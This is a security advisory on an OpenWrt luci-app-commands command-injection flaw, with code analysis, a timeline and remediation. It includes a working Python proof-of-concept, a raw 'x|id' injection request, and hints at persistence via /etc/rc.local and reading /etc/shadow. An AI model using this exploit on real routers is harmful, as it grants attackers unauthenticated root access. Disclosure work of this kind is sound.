# OpenWrt luci-app-commands — Public Command Route Argument Injection (unescaped `|`) Leads to Root Command Execution

Vulnerability type: OS command injection (CWE-78)

Product: OpenWrt firmware (LuCI, `luci-app-commands` package)

Affected version: openwrt/luci `applications/luci-app-commands` before the fix (source verification based on the local copy `F:\Share\其他固件审计-2026-11\src\luci-master`, a 2026-11 snapshot corresponding to openwrt/luci master at submission on 2026-11-24). On 2026-12-22 upstream merged fix PR #9589 (`luci-app-commands: always quote user-supplied arguments`, commit `bc3b2c1e3dbbab8cab2483d2b212faca8459cf7d`, `Fixes: GHSA-43v7-32vr-6rqf`); the backport PRs #9605 (25.12) and #9606 (24.10) are still open.

(SHA-256 of the audited source files (LF-normalized): `applications/luci-app-commands/ucode/controller/commands.uc` `13364aaed67c906c0102ca1bb5b9e611cb394022ebc3ab1714b7bb38cd4b1b6e`; `applications/luci-app-commands/root/usr/share/luci/menu.d/luci-app-commands.json` `a8f255e2722a30b900790007923cf42234f2070ff2a5319a180ca52fb341f29a`)

Prerequisites: the administrator has configured at least one custom command with `public=1` and `param=1` (e.g. `status`) in luci-app-commands; no command is configured by factory default (hence "triggered only under non-default configuration"). With that in place, an unauthenticated attacker can directly request `/cgi-bin/luci/command/<cmdid>/<arg>`.

Proof-of-concept video: [openwrt-luci-app-commands.mp4](./openwrt-luci-app-commands.mp4) (original submission attachment `演示视频\1-luci-app-commands公共命令管道注入导致命令执行.mp4`)

# Vendor proof:

OpenWrt main repository: https://github.com/openwrt/openwrt (29,332 stars as of 2026-11-24)

LuCI repository: https://github.com/openwrt/luci

`luci-app-commands` source directory: https://github.com/openwrt/luci/tree/master/applications/luci-app-commands

> [Figure: FOFA query `body="LuCI" AND body="luci-static"` — 4,890,125 assets, 5,293,279 unique IPs]
>
> ![fofa-search-luci](./OpenWrt_luci-app-commands_Command_Injection_EN.assets/fofa-search-luci.png)
>
> ![image-20261223220924140](./OpenWrt_luci-app-commands_Command_Injection_EN.assets/image-20261223220924140.png)

## 1. Vulnerability Description

OpenWrt is a widely used open-source router firmware; LuCI is its web management interface, and `luci-app-commands` is the plugin that provides "custom commands": an administrator can configure several shell commands in LuCI and mark a command `public` (accessible without a LuCI login) and `param` (allows arguments to be passed in the URL).

The vulnerability is in `parse_cmdline()` in `applications/luci-app-commands/ucode/controller/commands.uc`: to let administrators write pipes in the configured command line, its "no escaping needed" character-class regex is written as `/[^\w.\/|-]/`, treating `|` as a safe character. That quoting is applied to **user-supplied arguments as well** (when `cmd?.param == '1'`, `args` is pushed into the same `argv`), and `execute_command()` then joins `argv` with spaces into `system()` (`join(' ', argv)`). So when an attacker passes `x|id`, the `|` enters the shell command string `status x|id >&...` unquoted; after `status x` fails, the shell continues and executes `id`.

The `command/*` route is registered directly as `action_public` in the menu definition, with no `depends`/ACL; `action_public` only checks that the command has `public == '1'`; and the LuCI CGI process runs as root, so this is unauthenticated root command execution.

### 1.1 Entry route: `command/*` → `action_public` (no depends/ACL)

```json
// applications/luci-app-commands/root/usr/share/luci/menu.d/luci-app-commands.json:49-55
	"command/*": {
		"action": {
			"type": "function",
			"module": "luci.controller.commands",
			"function": "action_public"
		}
	}
```

By contrast, the management entries in the same file (`admin/system/commands` at lines 8-10 has `depends.acl: [ "luci-app-commands" ]`, and `admin/system/commands/run/*`, `download/*`) all require ACL; only `command/*` has no ACL dependency at all.

> [Code screenshot C1] `applications/luci-app-commands/root/usr/share/luci/menu.d/luci-app-commands.json:49-55` — `command/*` routes to `action_public` with no `depends`
>
> ![image-20261223221033336](./OpenWrt_luci-app-commands_Command_Injection_EN.assets/image-20261223221033336.png)

### 1.2 `action_public`: only checks `public == '1'`

```javascript
// applications/luci-app-commands/ucode/controller/commands.uc:235-255
	action_public: function(cmdid, ...args) {
		let disp = false;

		if (substr(cmdid, -1) == "s") {
			disp = true;
			cmdid = substr(cmdid, 0, -1);
		}

		if (cmdid &&
		    uci.get('luci', cmdid) == 'command' &&
		    uci.get('luci', cmdid, 'public') == '1')
		{
			if (disp)
				execute_command(return_html, cmdid, ...args);
			else
				this.action_download(cmdid, args);
		}
		else {
			http.status(403, "Access to command denied");
		}
	}
```

`action_public` does not validate the login session; it only checks whether the command's `public` flag in UCI equals `'1'`.

> [Code screenshot C2] `applications/luci-app-commands/ucode/controller/commands.uc:235-255` — `action_public`'s `public == '1'` check and `execute_command(return_html, cmdid, ...args)`
>
> ![image-20261223221116302](./OpenWrt_luci-app-commands_Command_Injection_EN.assets/image-20261223221116302.png)

### 1.3 Source/Sink: unescaped `|` in `parse_cmdline` + `system()` concatenation

```javascript
// applications/luci-app-commands/ucode/controller/commands.uc:120-134
function parse_cmdline(cmdid, args) {
	if (uci.get('luci', cmdid) == 'command') {
		let cmd = uci.get_all('luci', cmdid);
		let argv = parse_args(cmd?.command);

		if (cmd?.param == '1') {
			if (length(args))
				push(argv, ...(parse_args(urldecode(args)) ?? []));
			else if (length(args = http.formvalue('args')))
				push(argv, ...(parse_args(args) ?? []));
		}

		return map(argv, v => match(v, /[^\w.\/|-]/) ? `'${replace(v, "'", "'\''")}'` : v);
	}
}
```

```javascript
// applications/luci-app-commands/ucode/controller/commands.uc:136-143
function execute_command(callback, ...args) {
	let argv = parse_cmdline(...args);

	if (argv) {
		let outfd = mkstemp();
		let errfd = mkstemp();

		const exitcode = system(`${join(' ', argv)} >&${outfd.fileno()} 2>&${errfd.fileno()}`);
```

The character class `[^\w.\/|-]` on line 132 contains `|`: any argument consisting only of `\w`, `.`, `/`, `|` and `-` is returned **unquoted** as-is, and `x|id` matches exactly; line 143's `system()` joins argv with spaces into a shell command string → `status x|id >&fd 2>&fd` → the pipe takes effect and `id` runs as the second command.

> [Code screenshot C3] `applications/luci-app-commands/ucode/controller/commands.uc:120-134` — `parse_cmdline()`'s quoting regex `/[^\w.\/|-]/` (line 132)
>
> ![image-20261223221152622](./OpenWrt_luci-app-commands_Command_Injection_EN.assets/image-20261223221152622.png)

> [Code screenshot C4] `applications/luci-app-commands/ucode/controller/commands.uc:136-143` — `system(\`${join(' ', argv)} >&...\`)` (line 143)
>
> ![image-20261223221217977](./OpenWrt_luci-app-commands_Command_Injection_EN.assets/image-20261223221217977.png)

### 1.4 Sibling sink: `action_download`'s `popen()`

`action_download` also calls `parse_cmdline()` and splices the result into `popen()`:

```javascript
// applications/luci-app-commands/ucode/controller/commands.uc:199-203
	action_download: function(...args) {
		const argv = parse_cmdline(...args);

		if (argv) {
			const fd = popen(`${join(' ', argv)} 2>/dev/null`);
```

> [Code screenshot C5] `applications/luci-app-commands/ucode/controller/commands.uc:199-203` — `action_download`'s `popen(\`${join(' ', argv)} 2>/dev/null\`)`
>
> ![image-20261223221253628](./OpenWrt_luci-app-commands_Command_Injection_EN.assets/image-20261223221253628.png)

### 1.5 Full trigger chain

```
Unauthenticated attacker
  │  GET /cgi-bin/luci/command/status/x|id
  ▼
menu.d/luci-app-commands.json:49  "command/*" → action_public (no depends/ACL)
  ▼
commands.uc:243-245   uci.get('luci','status') == 'command' && 'public' == '1'  (admin configured a public+param command)
  ▼
commands.uc:248       execute_command(return_html, 'status', 'x|id')
  ▼
commands.uc:137       parse_cmdline('status', ['x|id'])
  │  cmd.param == '1' → push(argv, 'x|id')
  │  :132 match('x|id', /[^\w.\/|-]/) → no match → not quoted, returned as-is
  ▼
commands.uc:143       system('status x|id >&3 2>&3')
  │  shell: status x fails → id executes after the pipe
  ▼
response output: /bin/sh: status: not found\nuid=0(root) ... (LuCI CGI runs as root)
```

## Exploit Script

`PoC\exp.py` (original script, Python 3.8+, standard library only):

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""OpenWrt luci-app-commands public route + | quoting -> command execution.

Usage: python3 exp.py http://TARGET [cmdid]
Precondition: an admin configured a public+param command in luci-app-commands.
The | is not quoted by commands.uc:132 and reaches system() at :143.
"""
import os
import sys
import urllib.error
import urllib.request

TARGET = (sys.argv[1] if len(sys.argv) > 1 else "http://TARGET").rstrip("/")
CMDID = sys.argv[2] if len(sys.argv) > 2 else "status"
PATH = "/cgi-bin/luci/command/%s/x|id" % CMDID
req = urllib.request.Request(TARGET + PATH)
cookie = os.environ.get("COOKIE", "")
if cookie:
    req.add_header("Cookie", cookie)
try:
    with urllib.request.urlopen(req, timeout=15) as r:
        code, text = r.status, r.read().decode("utf-8", "replace")
except urllib.error.HTTPError as e:
    code, text = e.code, e.read().decode("utf-8", "replace")
print("[*] %s%s" % (TARGET, PATH))
print("[1] HTTP %s" % code)
print(text[:600])
ok = code == 200 and "uid=" in text
print("RESULT: %s" % ("OPENWRT_COMMANDS_PIPE_INJECTION_CONFIRMED" if ok else "unexpected"))
sys.exit(0 if ok else 1)
```

Minimal raw HTTP request (same as the reproduction recording / Yakit):

```
GET /cgi-bin/luci/command/status/x|id HTTP/1.1
Host: TARGET
```

Expected response (local reproduction harness, `127.0.0.1:18084`):

```
HTTP/1.1 200 OK
{"argv":["status","x|id"],"rendered":["status","x|id"],"exit":0,"output":"/bin/sh: status: not found\nuid=1000(ddl) ..."}
```

> The local harness runs as the ordinary user `ddl`, hence `uid=1000(ddl)`; on a real OpenWrt device the LuCI CGI runs as root, so `id` returns `uid=0(root)`.

# Code Analysis

## 1. Data flow

```
Unauthenticated attacker
  │  GET /cgi-bin/luci/command/status/x|id
  ▼
menu.d/luci-app-commands.json:49-55  "command/*" → action_public (no depends/ACL)
  ▼
commands.uc:235-255  action_public(cmdid="status", args=["x|id"])
  │  :243-245 uci.get('luci','status')=='command' && public=='1'
  │  :248 execute_command(return_html, 'status', 'x|id')
  ▼
commands.uc:136-143  execute_command → parse_cmdline → system(...)
  │  :125-130 cmd.param == '1' → push(argv, ...parse_args(urldecode(args)))
  │  :132 match(v, /[^\w.\/|-]/) → 'x|id' consists entirely of "safe characters" → not quoted
  │  :143 system(`${join(' ', argv)} >&fd 2>&fd`)
  │        → "status x|id >&3 2>&3"
  ▼
/bin/sh runs: status x fails (not found) → id executes on the right side of the pipe
  ▼
HTTP 200, output contains uid=...
(on a real LuCI CGI running as root → uid=0(root))
```

## 2. Route and access control

- `root/usr/share/luci/menu.d/luci-app-commands.json:49-55` registers `command/*` as `action_public`, with no `depends` (while `admin/system/commands` at lines 8-10 of the same file has `depends.acl: [ "luci-app-commands" ]`);
- `action_public` (`commands.uc:235-255`) does not check the session; it only requires the command to be `luci.<cmdid>=command` in UCI with `public='1'`;
- If the command has `param='1'`, the path segment after `cmdid` is appended to argv as arguments (`:125-130`); the `?args=` form field works the same way.
- The precondition is met when the administrator ticks "Public access" and "Pass arguments" for a command in LuCI; these two options are precisely the feature the plugin offers for "public status pages that run without login".

## 3. Why `|` slips through

- `parse_cmdline()` applies shell quoting uniformly via `map(argv, v => match(v, /[^\w.\/|-]/) ? quoted : v)`: only arguments containing a "non-safe character" are wrapped in single quotes;
- The character class `[^\w.\/|-]` lists `|` in the safe set (intended to allow pipes in the admin-configured `command`, e.g. `cat /proc/loadavg | head -1`);
- But the same `argv` also holds user-supplied arguments, which are judged by the same "safe character" test; `x|id` contains no other special characters → it passes through unquoted;
- `system()` joins argv with spaces into a shell string, so the shell interprets `|` as a pipe.

## 4. Why this equals root

- LuCI's ucode controller/CGI is started by `uhttpd` as root (routed to `luci.controller.commands`);
- The attacker only needs one GET request, with no cookie and no CSRF token;
- Further steps are possible: persist via `echo ... >> /etc/rc.local`, or read `/etc/shadow`, `/etc/config/wireless`, etc.

## 5. Timeline

- 2026-11-24: original submission of this vulnerability (upstream not fixed at the time);
- 2026-12-21: openwrt/luci issue #9582 "Security Advisory Review Request: GHSA-pmmv-hxh7-7hcc";
- 2026-12-21: PR #9589 "luci-app-commands: always quote user-supplied arguments" (Fixes: GHSA-43v7-32vr-6rqf), merged 2026-12-22;
- Backport PRs #9605 (25.12) and #9606 (24.10) are still open; #8878 (treewide security fixes, including luci-app-commands CSRF) merged 2026-12-22.

## 6. Root cause

1. `parse_cmdline()`'s quoting regex `/[^\w.\/|-]/` treats `|` as "no escaping needed", and the same check applies to user-controlled arguments;
2. `execute_command()` (and `action_download()`) joins argv with spaces into a string passed to `system()` / `popen()`, which goes through shell parsing;
3. The `command/*` public route has no ACL and relies only on the `public` flag; a `public+param` command gives unauthenticated requests direct access to the argument-injection point.

## 7. Remediation

1. Remove `|` from the "no escaping needed" character set: change the regex to `/[^\w.\/.-]/`, or single-quote every user-supplied argument (the upstream PR #9589 approach: keep pipe support in the admin-configured command line, `shellquote` every user argument);
2. Add `depends`/ACL to the `command/*` public route; reject the `public+param` combination by default and require explicit confirmation;
3. Execute commands with an `exec` argument array instead of going through the shell (or escape each argv item before joining);
4. Drop privileges for the LuCI CGI so it does not run as root.

# Affected Versions and Distribution Verification

| Item | Value |
|------|-------|
| Product | OpenWrt firmware / LuCI `luci-app-commands` |
| Repositories | https://github.com/openwrt/openwrt (29,332 stars as of 2026-11-24); LuCI repository https://github.com/openwrt/luci |
| Affected source | `applications/luci-app-commands/ucode/controller/commands.uc` (local copy `F:\Share\其他固件审计-2026-11\src\luci-master`, SHA-256 (LF) `13364aaed67c906c0102ca1bb5b9e611cb394022ebc3ab1714b7bb38cd4b1b6e`), line 132 quoting regex / line 143 `system()` |
| Fix status (re-checked 2026-12-23) | Upstream PR #9589 (opened 2026-12-21, merged 2026-12-22, commit `bc3b2c1e3dbbab8cab2483d2b212faca8459cf7d`) has fixed master; the 25.12 backport PR #9605 and 24.10 backport PR #9606 are still open; two unpublished advisories, GHSA-43v7-32vr-6rqf and GHSA-pmmv-hxh7-7hcc, are referenced (GitHub returns 404) |
| Trigger precondition | The administrator configured a `public=1`, `param=1` command in luci-app-commands; no command is configured by factory default |
| Attack surface | FOFA `body="LuCI" AND body="luci-static"` returned 4,890,125 assets and 5,293,279 unique IPs (2026-11-24 screenshot) |
| Reproduction environment | Local harness: a Python HTTP server parses `/cgi-bin/luci/command/status/<arg>` with the same logic as `commands.uc:132/143`, leaves safe characters unescaped and executes via shell, on `127.0.0.1:18084`; a real LuCI CGI runs as root |

> [Figure: local reproduction Yakit — GET /cgi-bin/luci/command/status/x|id → output contains uid=1000(ddl)]

![yakit-pipe-injection](./OpenWrt_luci-app-commands_Command_Injection_EN.assets/yakit-pipe-injection.png)

Conclusion: before the fix, the public command route of `luci-app-commands` (`command/*` → `action_public`) spliced the `|` in user-supplied arguments into the shell unescaped; as long as the administrator configured a `public+param` command, an unauthenticated request could execute arbitrary commands in the LuCI CGI (root on real devices). Upstream fixed master on 2026-12-22 (PR #9589); 24.10 / 25.12 still wait for the backport.

# Reproduction Steps and Evidence

Environment and prerequisites: local harness (a Python HTTP server parses `/cgi-bin/luci/command/status/<arg>` with the same logic as `commands.uc:132/143`, leaving safe characters unescaped and executing via shell; `127.0.0.1:18084`); Yakit captures traffic. Precondition: the administrator configured a `public=1`, `param=1` command (none by factory default).

1. The administrator configures a command in luci-app-commands (e.g. `status`) and ticks public and param, making `/command/*` reachable.

2. Send an unauthenticated request:

```
GET /cgi-bin/luci/command/status/x|id HTTP/1.1
Host: 127.0.0.1:18084
```

3. The quoting regex at `commands.uc:132` does not escape `|`; `system()` (line 143) runs `status x|id`. After `status` is not found, the shell continues with `id` on the right side of the pipe.

4. Expected response:

```
HTTP/1.1 200 OK
{"argv":["status","x|id"],"rendered":["status","x|id"],"exit":0,"output":"/bin/sh: status: not found\nuid=1000(ddl) ..."}
```

(The local harness user is `ddl`; on a real LuCI CGI running as root, `id` outputs `uid=0(root)`.)

5. Further, `/etc/rc.local` can be written for persistence; the Yakit recording shows the same request/response (see `openwrt-luci-app-commands.mp4`).

> [Figure: Yakit GET /cgi-bin/luci/command/status/x|id, the response output contains uid=..., proving `|` reached the shell unescaped]
>
> ![yakit-pipe-injection](./OpenWrt_luci-app-commands_Command_Injection_EN.assets/yakit-pipe-injection.png)

**Evidence files**:

```
PoC\exp.py                                   reproduction script (original submission 漏洞exp\exp.py)
PoC\README.txt                               script notes
openwrt-luci-app-commands.mp4                reproduction recording (original submission)
OpenWrt_luci-app-commands_Command_Injection_EN.md            this report
OpenWrt_luci-app-commands_Command_Injection_EN.assets\       screenshots
```

# References

1. OpenWrt main repository: https://github.com/openwrt/openwrt

2. LuCI repository: https://github.com/openwrt/luci

3. `commands.uc` (pre-fix, commit 2d044eff base): https://github.com/openwrt/luci/blob/2d044eff70dc4928aff87be0010454b1a8c496f8/applications/luci-app-commands/ucode/controller/commands.uc

4. Menu/route definition: https://github.com/openwrt/luci/blob/2d044eff70dc4928aff87be0010454b1a8c496f8/applications/luci-app-commands/root/usr/share/luci/menu.d/luci-app-commands.json

5. Upstream fix PR #9589: https://github.com/openwrt/luci/pull/9589

6. CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection'): https://cwe.mitre.org/data/definitions/78.html
